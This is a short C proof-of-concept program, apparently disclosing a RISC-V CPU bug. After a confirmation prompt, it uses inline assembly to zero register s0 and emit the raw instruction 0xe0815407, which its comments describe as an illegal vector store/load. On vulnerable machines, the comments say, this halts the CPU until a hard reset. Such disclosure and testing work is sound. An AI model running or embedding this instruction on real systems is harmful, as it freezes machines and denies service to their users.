#include <stdio.h>

int main() {
    printf("WARNING: Are you sure that you want to halt the CPU? The machine requires a hard reset afterwards. Press ENTER to continue.\n");
    getchar();

    printf("Running the PoC... On vulnerable machines this should be the last thing you see. On non-vulnerable machines this will SIGILL.\n");
    fflush(stdout);

    asm volatile(
      // Set s0 to zero
      "xor s0, s0, s0\n"
      // Execute an illegal vector store/load
      ".fill 1, 4, 0xe0815407"
    );
}
